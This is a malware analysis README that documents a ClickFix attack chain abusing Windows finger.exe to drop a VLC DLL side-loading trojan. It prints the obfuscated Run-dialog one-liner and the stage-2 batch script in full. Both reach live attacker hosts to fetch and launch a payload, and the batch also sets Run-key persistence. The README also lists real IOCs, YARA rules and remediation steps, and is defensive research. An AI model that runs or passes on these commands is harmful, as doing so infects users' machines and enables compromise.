# Finger LOLBin → VLC-sideload dropper

Analysis of a ClickFix-style one-liner that abuses Windows `finger.exe` (TCP/79) as a stealth
downloader. The finger server returns a batch script that stages a legitimate signed
VideoLAN `vlc.exe` next to a trojanised `libvlc.dll`, registers an `HKCU` Run-key persistence
entry, and launches `vlc.exe` so the fake DLL side-loads into it. The fake DLL then runs a
process-hollowing-shaped loader that unpacks a payload carried in its `.rsrc` section.

- **Analysed:** 2026-12-12 18:42–18:47 UTC
- **Status at analysis time:** finger C2 live; `1egrbt.com` nginx up but origin returning 502
- **Nothing was executed.** All stages were captured with `curl` / a minimal `socket` client
    and read statically. See [Methodology](#methodology).

> [!WARNING]
> This repository contains live malware. `work/samples/` holds the finger response, the
> delivered zip, the legitimate signed `vlc.exe`, and the trojanised `libvlc.dll` **unencrypted**.
> `samples/CONTENTS.sha256` lists every byte. Don't run anything from either location outside
> an isolated analysis environment. Some antivirus products may quarantine files from `work/`
> when the repo is cloned.

<img width="1515" height="1048" alt="image" src="https://github.com/user-attachments/assets/75b1b763-113d-45e5-a7f4-438a5f180d79" />

Clipboard payload (as pasted into the Windows Run dialog):

```text
%comspec% /c "set v=199_91_220_12&for %i in (%windir%\system32\fing*.exe)do @call %i dlvbuc@%v:_=.%>%temp%\s.cmd&&start /min %temp%\s.cmd& rem                                            --------------------------------- Press Enter"
```

In the Run dialog the viewport is narrow; only the right-most text is visible, so the victim
sees `--------------------------------- Press Enter`. Pressing Enter runs the whole line.

## Contents

- [TL;DR](#tldr)
- [Infection chain](#infection-chain)
- [Stage-by-stage analysis](#stage-by-stage-analysis)
- [Trojanised `libvlc.dll` analysis](#trojanised-libvlcdll-analysis)
- [Where the data goes](#where-the-data-goes)
- [C2 infrastructure](#c2-infrastructure)
- [Live C2 snapshot](#live-c2-snapshot)
- [IOCs](#iocs)
- [Detection](#detection)
- [Remediation](#remediation)
- [Methodology](#methodology)
- [Repository layout](#repository-layout)

## TL;DR

1. The victim is tricked (ClickFix "verify you are human" lure) into pressing **Win+R, Ctrl+V, Enter**.
   The clipboard holds the one-liner above. The visible trailing `Press Enter` text is a decoy; the
   real command is to the left, hidden by Run-dialog overflow.
2. `cmd.exe` locates `finger.exe` with a wildcard (`%windir%\system32\fing*.exe`), rebuilds the IP
   `199.91.220.12` from the obfuscated `199_91_220_12` via CMD substring substitution (`%v:_=.%`),
   queries `dlvbuc@199.91.220.12`, and redirects the response into `%TEMP%\s.cmd`, which is then
   launched minimised.
3. The finger server at `199.91.220.12:79` replies with a 705-byte blob: 68 leading CRLFs plus a
   batch script that `curl`s `https://1egrbt.com/qwe/storage6.zip` into `%APPDATA%\sysdrv\`,
   extracts it with `tar.exe`, writes an `HKCU\...\Run\VideoLANCache` entry, and launches `vlc.exe`.
4. The zip contains the real signed `vlc.exe 3.0.20` and a MSVC-built `libvlc.dll` with
   spoofed VideoLAN `VERSIONINFO` and only **19 exports** — exactly the surface `vlc.exe` imports.
5. Inside the fake DLL, `libvlc_new` jumps to a stub that resolves `CreateProcessA`,
   `NtAllocateVirtualMemory`, `VirtualAlloc`/`Protect`/`Free`, `AddVectoredExceptionHandler`,
   `Get/SetThreadContext`, `ResumeThread` and friends via stack-string + `GetProcAddress` —
   a textbook process-hollowing surface. It also references `App Paths\CMMGR32.EXE` as a plausible
   hollowing target.
6. The next-stage payload is carried in a custom resource (`type 299`, name `444`, 1,710,532 bytes)
   whose *odd* bytes are all a constant `0x18` pad, leaving a 855,266-byte interleaved stream.
   Two further resources (`299/154` 46 B, `299/180` 17 121 B) look like matching key material and a
   second encrypted module. The next decryption layer is only applied at runtime by the stub and
   was deliberately not traced.

## Infection chain

```mermaid
flowchart TD
    A["ClickFix lure<br/>user pastes one-liner<br/>into Win+R, Enter"] --> B["cmd.exe /c<br/>%v:_=.% -> 199.91.220.12<br/>fing*.exe glob -> finger.exe"]
    B -->|"finger dlvbuc@199.91.220.12<br/>TCP/79"| C["Stage 2: s.cmd<br/>%TEMP%\s.cmd<br/>705 B batch"]
    C -->|"start /min"| D["cmd.exe runs s.cmd"]
    D -->|"curl -sL<br/>https://1egrbt.com/qwe/storage6.zip"| E["storage6.zip<br/>%APPDATA%\sysdrv\v.zip"]
    E -->|"tar -xf"| F["%APPDATA%\sysdrv\<br/>vlc.exe (signed)<br/>libvlc.dll (trojanised)"]
    F -->|"HKCU ...\Run\VideoLANCache"| G["Logon persistence"]
    F -->|"start vlc.exe"| H["vlc.exe loads libvlc.dll<br/>(DLL side-loading)"]
    H -->|"libvlc_new -> fcn.180005610"| I["Stack-string API resolve:<br/>CreateProcessA<br/>NtAllocateVirtualMemory<br/>Get/SetThreadContext<br/>ResumeThread"]
    I -->|"decrypt .rsrc 299/444<br/>with 299/154+180 keys"| J["Final payload<br/>(process hollowing into<br/>CMMGR32.EXE?)"]
```

| Stage | Artefact | Size (B) | SHA-256 |
|---|---|---|---|
| 1 | clipboard one-liner | 232 | *(string, not a file)* |
| 2 | `finger_dlvbuc.sample` | 705 | `1d20931425603d0b1fd8a9868d5147f6a1546ee3e4d58577d8f7b64486b036fd` |
| 3 | `storage6.zip` | 1,644,198 | `47c77de175d37dfec362d0521d97665c26cfdb84ad636ebd0259880f9b93c0bd` |
| 4a | `storage6/vlc.exe` (benign host) | 989,312 | `6a72cc8649a63b017844c4c1f3885a250d1a982ffe5f1e58b6f1432fe9198e62` |
| 4b | `storage6/libvlc.dll` (trojan) | 2,016,496 | `1c1edc473e3dca79519c09ffa9354e414955c8e98a633428d1d5fe4b1a050fa0` |

Hashes for every captured file are listed in [`samples/CONTENTS.sha256`](samples/CONTENTS.sha256).

## Stage-by-stage analysis

### Stage 1: the ClickFix one-liner

```text
%comspec% /c "set v=199_91_220_12&for %i in (%windir%\system32\fing*.exe)do @call %i dlvbuc@%v:_=.%>%temp%\s.cmd&&start /min %temp%\s.cmd& rem                                            --------------------------------- Press Enter"
```

Expanded piece by piece:

| Fragment | Expands to / effect |
|---|---|
| `%comspec%` | `C:\Windows\System32\cmd.exe` |
| `/c "…"` | run the string and exit |
| `set v=199_91_220_12` | stash the IP with `_` instead of `.` to defeat IP-literal scanners |
| `for %i in (%windir%\system32\fing*.exe) do @call %i …` | wildcard-resolves `finger.exe` without ever writing `finger` as a literal string |
| `dlvbuc@%v:_=.%` | CMD substring substitution rebuilds `dlvbuc@199.91.220.12` at runtime |
| `@call %i dlvbuc@…` | runs `C:\Windows\System32\finger.exe dlvbuc@199.91.220.12` — a RFC-1288 query to TCP/79 |
| `>%temp%\s.cmd` | finger-server response body goes straight into `%TEMP%\s.cmd` |
| `&& start /min %temp%\s.cmd` | if finger succeeded, launch the resulting `.cmd` minimised so no window flashes |
| `& rem <~45 spaces> ---…--- Press Enter` | trailing comment. The Run dialog is single-line; the leading spaces push the attacker's trick string (`Press Enter`) to the right edge and the real command off the left edge, so the victim only sees the "Press Enter" instruction they were told to follow |

Three defence-evasion tricks worth noting:

- **No literal `finger`** anywhere in the command (the glob substitutes it).
- **No literal IPv4**; the `_` → `.` substitution runs after any clipboard scanner would see the string.
- **No visible script**: `start /min` hides the resulting cmd window, and the lure relies on the
  victim pressing Enter while the malicious text is scrolled out of sight.

### Stage 2: finger response (`s.cmd`)

The server answers every "known" query with the exact same 705-byte blob (68 × `\r\n` pad + 569 B
body). Any unknown user gets the stock `finger: no such user\r\n` (22 B). See
[`analysis/finger_server_behaviour.md`](analysis/finger_server_behaviour.md).

Body (whitespace-normalised, [`analysis/finger_payload.cmd`](analysis/finger_payload.cmd)):

```batch
@echo off
setlocal
set "P=%APPDATA%\sysdrv"
if not exist "%P%" mkdir "%P%"
curl -sL -o "%P%\v.zip" https://1egrbt.com/qwe/storage6.zip
tar -xf "%P%\v.zip" -C "%P%"
if not exist "%P%\vlc.exe"    goto :fail
if not exist "%P%\libvlc.dll" goto :fail
del "%P%\v.zip" >nul 2>&1
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v VideoLANCache /t REG_SZ /d "\"%P%\vlc.exe\"" /f >nul
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v VideoLANCache | find /i "vlc.exe" >nul || goto :fail
start "" "%P%\vlc.exe"
exit /b 0
:fail
exit /b 1
```

Notes:

- `curl.exe` and `tar.exe` have both shipped with Windows 10+ and Server 2019+, so the installer
  needs nothing besides `cmd.exe` and the live network.
- Persistence is the dumbest possible flavour: a value under `HKCU\…\Run` named `VideoLANCache`
  pointing at `%APPDATA%\sysdrv\vlc.exe`. The stage-2 script explicitly `reg query`s it afterwards
  and fails the install if the key did not land, so recovery routines can rely on the key's presence
  as an "installed OK" marker.
- `start ""` launches `vlc.exe` from the same directory the fake `libvlc.dll` sits in, satisfying
  the DLL search order and triggering side-loading (T1574.002).
- No obfuscation, no base64, no AMSI bypass. The whole stage is `@echo off`-clear.

### Stage 3: `storage6.zip`

| Field | Value |
|---|---|
| URL | `https://1egrbt.com/qwe/storage6.zip` |
| Size | 1,644,198 B |
| `Last-Modified` at capture | 2026-12-12 03:17:54 GMT |
| `Content-Type` | `application/zip` |
| `Content-Disposition` | `attachment` |
| `ETag` | `"6b1cbce2-1916a6"` |
| Origin IP at capture | `2.27.60.241` (nginx) |
| Members | `vlc.exe` (989,312 B), `libvlc.dll` (2,016,496 B) — deflate |

No further resources inside the zip.

### Stage 4a: `vlc.exe` — legitimate host

Textbook VideoLAN build:

- PE32+ x86-64 GUI, 14 sections, MinGW linker 2.27.
- Imports exactly the seven symbols shipped by upstream `libvlc.dll 3.0.20`:
  `libvlc_add_intf, libvlc_new, libvlc_playlist_play, libvlc_release, libvlc_set_app_id,
  libvlc_set_user_agent, libvlc_wait`.
- Also imports `WININET` (VLC's update checker), `SHELL32`, `USER32`, standard `msvcrt`.
- Carries a **20,072-byte Authenticode signature** at RVA `0xeca18` — i.e. a real VideoLAN
  code-signing certificate chain.
- Version-info is clean: `Copyright © 1996-2023 VideoLAN and VLC Authors`.
- `AddressOfEntryPoint = 0x32000`; `imphash = 8e8dd7ad3d2126158cbcb6c64d7f49db`.
- This binary is included only as a side-load host. It is **benign**; the attacker contributes
  nothing to it.

### Stage 4b: `libvlc.dll` — the dropper

The whole payload chain. Its only reason for being is to answer the imports vlc.exe needs,
decrypt a `.rsrc`-carried stage-3, and inject it.

## Trojanised `libvlc.dll` analysis

### Shape

| Property | Value | Note |
|---|---|---|
| PE type | PE32+ x86-64 DLL | |
| Size | 2,016,496 B | |
| SHA-256 | `1c1edc473e3dca79519c09ffa9354e414955c8e98a633428d1d5fe4b1a050fa0` | |
| imphash | `8cba3694b01de8de92dcfd1e04a2ef40` | |
| Linker | 14.44 | **MSVC 2022**. Real libvlc is MinGW; mismatch is an easy IoC. |
| Compile stamp | 2026-12-12 03:13:34 UTC | ~4 minutes before zip mtime; freshly baked |
| Signature dir | 776 B stub | not a valid Authenticode PKCS#7; a real signed libvlc has a full CMS blob |
| Sections | `.text` (196 KB, entropy 6.51), `.text3` (113 B — a one-instruction jump trampoline), `.rdata`, `.data`, `.pdata`, `.rsd`, **`.rsrc` 1.7 MB**, `.reloc`, `.didat` | `.text3` is the real entry point: `jmp fcn.180013c84` |
| Exports | **19** total | compare to real libvlc's hundreds |
| VERSIONINFO | spoofed `VideoLAN / libvlc.dll / 3.0.20.0 / Copyright В© 1996-2023 …` | **`В©`** (`U+0412 U+00A9`) betrays CP1251→UTF-8 double-encoding on the build host — a typical Russian-speaking actor tooling artefact |

### Exports

All 19 exports exist only because `vlc.exe` imports them (or because the original tool template
kept them). Every one is either a no-op stub or a thin wrapper around the real work:

| Export                      | Address      | Body |
|---|---|---|
| `libvlc_add_intf`           | `0x180009f40`| `xor eax, eax; ret` — returns 0 ("success") |
| `libvlc_new`                | `0x180009f50`| `sub rsp,0x28; call fcn.180005610; mov eax,1; add rsp,0x28; ret` — **this is the trigger** |
| `libvlc_playlist_play`      | `0x180009f70`| no-op stub |
| `libvlc_release`            | `0x180009f80`| no-op stub |
| `libvlc_set_app_id`         | `0x180009f90`| no-op stub |
| `libvlc_set_user_agent`     | `0x180009fa0`| no-op stub |
| `libvlc_wait`               | `0x180009fb0`| no-op stub |
| `libvlc_audio_get_volume`, `libvlc_clearerr`, `libvlc_errmsg`, `libvlc_free`, `libvlc_get_changeset`, `libvlc_get_compiler`, `libvlc_get_version`, `libvlc_media_new_path`, `libvlc_media_release`, `libvlc_printerr`, `libvlc_retain`, `libvlc_set_exit_handler` | `0x1800031…` range | no-op stubs returning 0 / NULL / fixed strings |

`vlc.exe`'s own startup calls `libvlc_new` almost immediately, so **that export is where the real
behaviour runs**.

### The real worker (`libvlc_new` → `fcn.180005610`)

The function at `0x180005610` is a classic manual API-resolve + stage-loader. Full dump in
[`analysis/libvlc_dropper_apis.txt`](analysis/libvlc_dropper_apis.txt); the short version:

- Builds `"kernel32.dll"` on the stack via three `mov dword [rbp+n], 0x????????`
  instructions (`kern` / `el32` / `.dll`) and calls `GetModuleHandleA`.
- Loads 128-bit SSE registers from a block of concatenated API-name constants at `.rdata:0x180033920`:
  `"CreateDirectoryAGetModuleHandleEGetEnvironmentVaWaitForSingleObjAddVectoredExcepGetThreadContextSetThreadContextNtAllocateVirtualMemory"`.
- Then resolves, one by one via `GetProcAddress`, the following APIs — all assembled 4 bytes at a
  time directly onto the stack (stack-string obfuscation):

  ```
  CreateFileA           WriteFile           CloseHandle           DeleteFileA
  CreateProcessA        GetTempPathA        CreateDirectoryA      GetEnvironmentVariableA
  VirtualAlloc          VirtualProtect      VirtualFree           CreateThread
  ResumeThread          WaitForSingleObject
  GetThreadContext      SetThreadContext    GetModuleHandleExA
  AddVectoredExceptionHandler                NtAllocateVirtualMemory
  GetLastError
  ```

  This exact set is the signature of a **process-hollowing / hooked-remote-thread injector**:
  spawn a suspended child, `NtAllocateVirtualMemory` + `WriteProcessMemory`-equivalent
  (here done by letting the stub itself write into the mapped image), rewrite the thread context
  with `SetThreadContext`, resume. `AddVectoredExceptionHandler` is used for anti-debug / control
  flow.
- The `.rdata` also references `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\CMMGR32.EXE`
  and `ProfileInstallPath`. `CMMGR32.EXE` (Connection Manager) is a stock, Microsoft-signed
  LOLBin that can be launched via `App Paths` without a full path and that natively opens network
  connections — a plausible hollowing target chosen for exactly that reason.
- `Microsoft\Windows\Installer\MSIXXXX.tmp` is also referenced, hinting at a stage that may stage
  intermediate blobs under the Windows Installer cache.

### The payload resources

Walked with [`tools/extract_rsrc.py`](tools/extract_rsrc.py); full write-up in
[`analysis/libvlc_resource_map.md`](analysis/libvlc_resource_map.md).

| Resource | Lang | Size | Role |
|---|---|---|---|
| `6 / 1 / 1033`     | 1033 | 194  | RT_STRING table (mostly empty) |
| `16 / 1 / 1033`    | 1033 | 772  | spoofed RT_VERSION (`Copyright В©` artefact) |
| `299 / 154 / 1033` | 1033 | 46   | high-entropy; looks like a key or nonce |
| `299 / 180 / 1033` | 1033 | 17,121 | high-entropy second-stage blob |
| `299 / 444 / 1033` | 1033 | **1,710,532** | **primary payload carrier** |

Resource `299/444` is the main carrier. Its **odd bytes are every one a constant `0x18` padding**
(50.20% of all bytes are `0x18`; zero of the 855,266 odd offsets deviate). Stripping the pad gives
an 855,266-byte interleaved stream with `sha256 6278814bffcc3c8b014e95c2a61b24be60bc8e7699026a4833b75f968f6c91c5`.
Neither this stream nor the raw blob yield an `MZ`/`PK`/`ELF` marker under plain XOR 0x18, XOR
with low single-byte keys, or nibble-unpacking. That is consistent with the loader doing a further
dynamic decryption at runtime using the material from `299/154` and `299/180`; reconstructing the
exact second-stage key schedule would require either dynamically tracing the loader or statically
reversing `fcn.180005610` beyond the API-resolve prologue. This report stops at the static
observation. [`tools/strip_padding.py`](tools/strip_padding.py) reproduces the
stripped stream for anyone who wants to continue.

### `vlc.exe` + `libvlc.dll` side-by-side sanity table

| Property | Real `vlc.exe` 3.0.20 | Fake `libvlc.dll` |
|---|---|---|
| Linker | 2.27 (MinGW) | 14.44 (MSVC 2022) |
| Compile stamp | 2058-09-08 (benign reproducible-build quirk) | 2026-12-12 03:13 UTC |
| Signature dir | 20,072 B (VideoLAN Authenticode) | 776 B (stub, not a valid CMS) |
| Export count | 1 (`WinMain`) | 19 — exactly covering vlc.exe's imports |
| `.rsrc` size | 76 KB | **1.7 MB** |
| Copyright string | `Copyright © 1996-2023 …` | `Copyright В© 1996-2023 …` |
| Imphash | `8e8dd7…49db` | `8cba36…ef40` |

Together these are five independent signals that `libvlc.dll` is not what it claims. Any one of
them is enough to fire on.

## Where the data goes

The captured chain never speaks to anything except the two attacker-controlled endpoints:

- **TCP/79** to `199.91.220.12` for stage 2 (the batch body).
- **HTTPS** `https://1egrbt.com/qwe/storage6.zip` for stage 3 (`vlc.exe` + `libvlc.dll`).

The injected final payload almost certainly brings its own C2 (not included in the carrier
shape we can see statically). Nothing was observed being sent back by the stages that were
collected here.

## C2 infrastructure

Resolved 2026-12-12 18:42 UTC:

| Host | Role | Protocol | IP at capture | Notes |
|---|---|---|---|---|
| `199.91.220.12` | stage-2 delivery (`dlvbuc@…`) | finger (TCP/79) | *(direct IP, no DNS)* | no PTR; custom/modified fingerd; returns `finger: no such user` for unknown names |
| `1egrbt.com` | stage-3 delivery (`/qwe/storage6.zip`) | HTTPS | `2.27.60.241` | nginx frontend; served the zip once, now returning `502 Bad Gateway` for every tested path |

The direct-IP LOLBin channel (finger) and the HTTPS edge (1egrbt.com) are decoupled; losing
either one breaks the chain but neither one knows about the other at the protocol level.

## Live C2 snapshot

- **Finger server (`199.91.220.12:79`)** — captured 2026-12-12 18:47 UTC
  - Empty query → 705 B payload (68 CRLF pad + 569 B batch).
  - `dlvbuc\r\n` → 705 B payload (identical).
  - `root\r\n`, `noexist\r\n` → 22 B `finger: no such user\r\n`.
  - Connect latency ~300 ms, response within 300 ms of the query line.
- **HTTPS `1egrbt.com`** — captured 2026-12-12 18:47 UTC
  - `GET /qwe/storage6.zip` → `200`, 1,644,198 B, `Last-Modified: Sat, 12 Dec 2026 03:17:54 GMT`,
    `ETag: "6b1cbce2-1916a6"`, `Content-Disposition: attachment`.
  - `GET /`, `GET /qwe/`, `GET /qwe/storage.zip`, `GET /qwe/storage1.zip` all return
    **`502 Bad Gateway`** (nginx edge, origin down). The specific `storage6.zip` path is served
    directly from the edge cache; the enumeration of `storage1..6.zip` strongly suggests a
    numbered rotation (one payload per campaign / per day).

## IOCs

Full list in [`iocs/iocs.csv`](iocs/iocs.csv), domains in [`iocs/domains.txt`](iocs/domains.txt),
IPs in [`iocs/ips.txt`](iocs/ips.txt). Summary:

- **Domains:** `1egrbt.com`.
- **IPs:** `199.91.220.12` (finger C2), `2.27.60.241` (1egrbt.com origin at capture time).
- **Finger user:** `dlvbuc` (`root`, `noexist`, etc. do not serve the payload).
- **URL:** `https://1egrbt.com/qwe/storage6.zip` (likely one of a `storage1..N.zip` series).
- **Host artefacts:**
  - `%TEMP%\s.cmd` — finger-written batch.
  - `%APPDATA%\sysdrv\{vlc.exe, libvlc.dll}` — persistent install.
  - `%APPDATA%\sysdrv\v.zip` — transient (deleted on success).
  - `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\VideoLANCache` — logon persistence, REG_SZ pointing at `%APPDATA%\sysdrv\vlc.exe`.
- **Hashes:** see the stage table above and [`samples/CONTENTS.sha256`](samples/CONTENTS.sha256).
- **Imphashes:** fake `libvlc.dll` = `8cba3694b01de8de92dcfd1e04a2ef40`.
- **PE tells:** `libvlc.dll` with linker 14.44, ≤19 exports, `.rsrc` > 1 MB, copyright containing
  `В©`.

## Detection

[`detection/finger_vlc_sideload.yar`](detection/finger_vlc_sideload.yar) contains three rules:

| Rule | Matches |
|---|---|
| `FingerClickFix_OneLiner_Clipboard`   | the Run-dialog one-liner (ASCII or UTF-16 wide), regardless of which IP / finger user is used |
| `FingerClickFix_Stage2_Batch`         | the delivered VLC-sideload batch script |
| `FakeVideoLAN_libvlc_dll_Dropper`     | the fake `libvlc.dll` by spoofed VideoLAN strings + stub exports + hollowing APIs + `CMMGR32.EXE` reference |

Validated against every sample (all expected hits) and against the real signed `vlc.exe 3.0.20`
and the entire `/usr/bin` of this Arch system (no false positives). Validate against your own
corpus before deploying.

Behavioural hunting ideas:

- Process chain `cmd.exe` → `finger.exe` → `cmd.exe` → `curl.exe` / `tar.exe` within seconds.
- `finger.exe` spawned with a `user@ip` command line where `ip` is a numeric literal (most
  benign `finger` invocations use a DNS name or no host at all).
- Writes to `%TEMP%\s.cmd` immediately after a `finger.exe` child exit.
- `vlc.exe` running under `%APPDATA%\...\sysdrv\` (legitimate VLC lives under
  `Program Files\VideoLAN\VLC\`).
- `HKCU\…\Run` values named `VideoLANCache`.
- Any `vlc.exe` whose imported `libvlc.dll` exports exactly 19 symbols or whose version-info
  contains the Cyrillic `В` character.
- `cmd.exe` started with a command line where spaces are used to push a `Press Enter` /
  `--- Press Enter ---`-style decoy to the right edge.

## Remediation

1. Delete the `HKCU` Run value `VideoLANCache`:
   `reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v VideoLANCache /f`.
2. Delete `%APPDATA%\sysdrv\` (`vlc.exe`, `libvlc.dll`, leftover `v.zip`).
3. Delete `%TEMP%\s.cmd`.
4. Treat the account as compromised — process hollowing into a long-lived Microsoft-signed
   LOLBin means the attacker's final payload may already have executed arbitrary code in user
   context. Sign out of all sessions, rotate passwords/tokens used since infection, and consider
   full reimage on sensitive hosts.
5. Block the IOC IP and domain at the perimeter. Finger is on **TCP/79**, which is usually a
   non-event to block outright at the network edge — few legitimate workflows need it.
6. For managed fleets:
   - Remove `finger.exe` from the Features set (`Optional Features → Remote Differential
     Compression API Support`, or simply block the binary through AppLocker /
     Windows Defender ASR rule `Block execution of potentially obfuscated scripts` + a path
     rule for `C:\Windows\System32\finger.exe`).
   - WDAC / AppLocker: deny `vlc.exe` under `%APPDATA%\` and `%LOCALAPPDATA%\`.
   - Egress-filter outbound TCP/79 at the firewall.

## Methodology

What was done, in order:

1. **Stage 1.** Read the clipboard one-liner statically, expanded every CMD construct on paper.
2. **Stage 2.** Connected to `199.91.220.12:79` with `curl telnet://…` and also with a small
   Python `socket` client. Issued four queries (empty, `dlvbuc`, `root`, `noexist`) to map
   server behaviour. Saved the raw 705-byte response and its sha256.
3. **Stage 3.** `curl -sSL https://1egrbt.com/qwe/storage6.zip -D headers.txt -o storage6.zip`.
   Also hit `/`, `/qwe/`, `/qwe/storage.zip`, `/qwe/storage1.zip` to establish the
   serving pattern (edge nginx, origin down).
4. **Unzip.** `unzip -l` then `unzip -o -q`. Two members: `vlc.exe`, `libvlc.dll`.
5. **PE triage.** Hashes (`sha256`, `md5`, `imphash`), compile stamps, linker versions, section
   table, VERSIONINFO, Authenticode directory size, full import and export tables — with
   `pefile`.
6. **Resource walk.** [`tools/extract_rsrc.py`](tools/extract_rsrc.py) dumped every leaf of the
   fake DLL's `.rsrc` tree. Byte-frequency analysis identified the `0x18` pad pattern in
   `299/444`. [`tools/strip_padding.py`](tools/strip_padding.py) reproduced the 855,266-byte
   interleaved stream.
7. **Disassembly** of the fake DLL: `radare2 -A`. Followed the entry trampoline in `.text3`
   to `fcn.180013c84` (DLL CRT-style init) and the `libvlc_new` body to `fcn.180005610`
   (the stack-string API-resolver + loader).
8. **Legit vs fake comparison.** Same pass on the signed `vlc.exe` from the same zip, to
   establish ground truth for linker, signature size, imphash and version-info encoding.
9. **Detection.** Wrote YARA rules for the clipboard one-liner, the delivered batch and the fake
   DLL. Verified that all three fire on the live samples, that they do not fire on the real
   `vlc.exe 3.0.20`, on the helper tools in this repo, or on the system's `/usr/bin`.
10. **Packaging.** Wrote this README and the IOCs.

**What was deliberately *not* done:**

- No stage was executed, on Windows or anywhere else.
- No payload was decrypted dynamically; `fcn.180005610` was read, not run. The next decryption
  layer and the identity of the final payload (stealer / loader family) are therefore not
  established here.
- Only two `/qwe/storage*.zip` neighbour paths were probed (`storage.zip`, `storage1.zip`).
  No attempt was made to brute-force the full numbering space.
- Requests were made from the analyst's own IP without a VPN. The operator can see those IPs
  fetching finger `dlvbuc@` and `/qwe/storage6.zip`.

**Environment:** Arch Linux, Python 3 (`pefile 2024.8.26`), `curl 8.x`, `unzip`, `radare2`,
`yara`.

## Repository layout

```text
.
├── README.md                       this document
├── analysis/
│   ├── finger_payload.cmd          whitespace-normalised stage-2 batch
│   ├── finger_payload.raw.bin      exact bytes as returned by the finger server (with CRLF pad)
│   ├── finger_server_behaviour.md  table of query/response behaviours
│   ├── libvlc_dropper_apis.txt     APIs resolved by the fake libvlc_new
│   └── libvlc_resource_map.md      .rsrc walk of the fake DLL
├── detection/
│   └── finger_vlc_sideload.yar     three YARA rules
├── iocs/
│   ├── iocs.csv                    all indicators with context
│   ├── domains.txt                 domain blocklist
│   └── ips.txt                     IP blocklist
├── samples/
│   ├── CONTENTS.sha256             hashes of every captured file
│   └── README.md                   how to re-pack samples.7z if wanted
├── tools/
│   ├── finger_fetch.py             minimal RFC-1288 client, defaults to dlvbuc@199.91.220.12
│   ├── extract_rsrc.py             dump every .rsrc leaf of a PE
│   └── strip_padding.py            remove the 0x18 pad from resource 299/444
└── work/                           raw analysis working folder, unencrypted
    ├── samples/
    │   ├── finger_dlvbuc.sample            raw finger-server response
    │   ├── storage6.zip                    stage-3 download
    │   ├── storage6.headers.txt            HTTP headers for the download
    │   └── storage6/{vlc.exe, libvlc.dll}  zip contents
    └── scratch/
        └── libvlc_rsrc/
            ├── type6_string.bin
            ├── type16_version.bin
            ├── type299_name154_key.bin
            ├── type299_name180_second_stage.bin
            ├── type299_name444_carrier.bin   (raw, with 0x18 pad)
            └── 299_444.payload.bin           (odd bytes stripped — next encryption layer)
```

### Using the tools

```bash
# Re-fetch the finger payload
python3 tools/finger_fetch.py -o /tmp/s.cmd dlvbuc@199.91.220.12
cat /tmp/s.cmd

# Dump the fake DLL's .rsrc tree
pip install pefile
python3 tools/extract_rsrc.py work/samples/storage6/libvlc.dll /tmp/rsrc/

# Strip the 0x18 interleave pad from the primary carrier
python3 tools/strip_padding.py /tmp/rsrc/ID_299_ID_444_ID_1033.bin /tmp/carrier_stripped.bin
```

All three scripts are sample-touching code. Run them inside an analysis VM.
